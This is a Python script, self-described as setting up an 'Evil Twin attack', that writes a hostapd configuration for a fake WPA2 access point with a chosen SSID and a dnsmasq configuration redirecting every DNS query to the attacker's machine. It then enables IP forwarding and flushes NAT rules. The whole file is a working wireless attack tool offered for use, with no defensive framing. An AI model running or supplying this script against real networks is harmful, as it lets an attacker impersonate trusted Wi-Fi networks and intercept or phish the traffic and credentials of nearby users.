import subprocess
import sys
import os
import signal
import argparse

def get_ip_prefix():
    try:
        # Get the IP address of the system
        output = subprocess.check_output(["hostname", "-I"])
        ip_address = output.decode().strip().split()[0]
        ip_prefix = ".".join(ip_address.split(".")[:3]) + "."
        return ip_prefix
    except Exception as e:
        print(f"Error getting IP prefix: {e}")
        return None

def overwrite_hostapd_conf(interface, ssid, channel, password):
    hostapd_conf_content = f"""interface={interface}
driver=nl80211
ssid={ssid}
hw_mode=g
channel={channel}
auth_algs=1
wpa=2
wpa_passphrase={password}
wpa_key_mgmt=WPA-PSK
rsn_pairwise=CCMP
"""
    try:
        with open("/etc/hostapd/hostapd.conf", "w") as file:
            file.write(hostapd_conf_content)
        print("hostapd.conf has been overwritten successfully.")
    except Exception as e:
        print(f"Error writing to hostapd.conf: {e}")

def overwrite_dnsmasq_conf(interface, ip_prefix):
    dnsmasq_conf_content = f"""interface={interface}
dhcp-range={ip_prefix}10,{ip_prefix}50,12h
dhcp-option=3,{ip_prefix}1
dhcp-option=6,{ip_prefix}1
address=/#/{ip_prefix}1
"""
    try:
        with open("/etc/dnsmasq.conf", "w") as file:
            file.write(dnsmasq_conf_content)
        print("dnsmasq.conf has been overwritten successfully.")
    except Exception as e:
        print(f"Error writing to dnsmasq.conf: {e}")

def run_hostapd():
    try:
        subprocess.run(["sudo", "hostapd", "/etc/hostapd/hostapd.conf"])
    except Exception as e:
        print(f"Error running hostapd: {e}")

def run_dnsmasq():
    try:
        subprocess.run(["sudo", "dnsmasq", "-C", "/etc/dnsmasq.conf", "-d"])
    except Exception as e:
        print(f"Error running dnsmasq: {e}")

def enable_ip_forwarding():
    try:
        subprocess.run(["sudo", "sysctl", "-w", "net.ipv4.ip_forward=1"])
    except Exception as e:
        print(f"Error enabling IP forwarding: {e}")

def flush_iptables():
    try:
        subprocess.run(["sudo", "iptables", "-t", "nat", "-F"])
    except Exception as e:
        print(f"Error flushing iptables: {e}")

if __name__ == "__main__":
    parser = argparse.ArgumentParser(description='Setup an Evil Twin attack with the specified SSID, channel, and password.')
    parser.add_argument('ssid', type=str, help='The SSID for the fake access point.')
    parser.add_argument('channel', type=int, help='The channel for the fake access point.')
    parser.add_argument('password', type=str, help='The password for the fake access point.')
    args = parser.parse_args()

    ssid = args.ssid
    channel = args.channel
    password = args.password

    # Get the wireless interface
    interface = "wlan0"  # Replace this with the actual wireless interface if necessary

    # Overwrite the hostapd configuration
    overwrite_hostapd_conf(interface, ssid, channel, password)

    # Run hostapd
    run_hostapd()

    # Get the IP prefix
    ip_prefix = get_ip_prefix()
    if not ip_prefix:
        sys.exit(1)

    # Overwrite the dnsmasq configuration
    overwrite_dnsmasq_conf(interface, ip_prefix)

    # Run dnsmasq
    run_dnsmasq()

    # Enable IP forwarding
    enable_ip_forwarding()

    # Keep the script running until interrupted
    print("Press Ctrl+C to stop the script...")
    signal.pause()
